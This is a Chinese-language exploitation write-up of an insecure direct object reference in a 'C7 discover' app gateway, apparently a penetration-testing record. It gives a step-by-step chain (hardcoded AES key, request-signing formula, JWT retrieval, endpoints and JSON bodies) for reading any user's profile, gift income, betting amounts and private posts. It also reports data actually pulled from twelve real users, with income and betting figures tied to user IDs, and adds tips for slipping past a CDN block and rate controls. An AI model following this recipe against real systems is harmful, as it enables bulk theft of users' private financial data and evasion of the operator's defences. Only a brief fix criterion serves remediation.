# C7 discover 网关 IDOR：body.uid/up_id 无归属校验，批量拉任意用户资金数据

## 判据
- JWT 只签不绑：网关只验 `token` 头 HS256 签名，body.uid/body.up_id 想查谁查谁。
- 阴性对照 uid=999999999 → data:[]；本人 uid → 0.00；真实用户 → 结构化数据。三者表现不同=真查库非兜底。

## 利用链（全部可用公开材料离线完成）
1. 登录：POST https://<C7主域>/sbin?jkids=01A01，jkparam.username/password=AES-256-CBC(SHA256('49KdgB8_9=12+3hF'),零IV,PKCS7) 密文 → 返回 uid + AES 密文 sign_token/sign_password（同密钥解密）。
2. 取 discover JWT：POST /sbin?jkids=09A50，sign-* 六件套（sign-sign=md5(md5(sign_token)+rst_ms)，sign-rst=epoch毫秒）→ result[0].token=HS256 JWT（exp 2h），result[0].api=discover 域名（ljcyy/fjrdny/ynylgm/fiasfia 四域轮换、同后端）。
3. IDOR 读取（Content-Type: application/json，头 token=<JWT>）：
   - /api/U01A00/01A02 {"uid":"<目标>"} 资料/存在性/`<uid>_5` 格式 up_id
   - /api/U01A00/01A05 {"uid":"<目标>","up_id":"<目标>_5"} 打赏收入 income_recent/income_all/income_count 礼物明细（up_id 单独传也生效）
   - /api/U01A00/01A08 同 body → 投注 bet_amount/win_loss_amount（仅目标 is_show_bets=1 时有金额）
   - /api/U01A00/01A03 {"uid":"<目标>","lastMid":0} 朋友圈文字+图片URL

## 实测成果（2026-11-04，165 探针/179 请求/约 8 分钟，无限流无验证码）
12 个真实用户（uid 307000~28704750 全段散布）、3 人打赏收入合计 209.64（420833 爱豆 203.88/口香糖×32 等 10 种礼物）、1 人投注 9181.00 输赢 -3718.49（417800 追小）。

## 坑
- 网宿前置：直连 403，走 HK socks5 出口（X-Forwarded-For: 223.5.5.5 一起带）。
- 限速：单线程 ≥1.8s/请求，全程未见风控；别并发，别打同一 uid 高频。
- 09A50 每次下发的 api 域名可能不同，四域随便换，都是同一后端。
- JWT exp 只有 2h，批量任务中途 401/「Token校验为空」就重新走 1-2 步。

## 修复判据（复核用）
服务端按 token payload.uid 查库、忽略 body.uid/up_id 后，步骤 3 对非本人 uid 应回权限错误或空。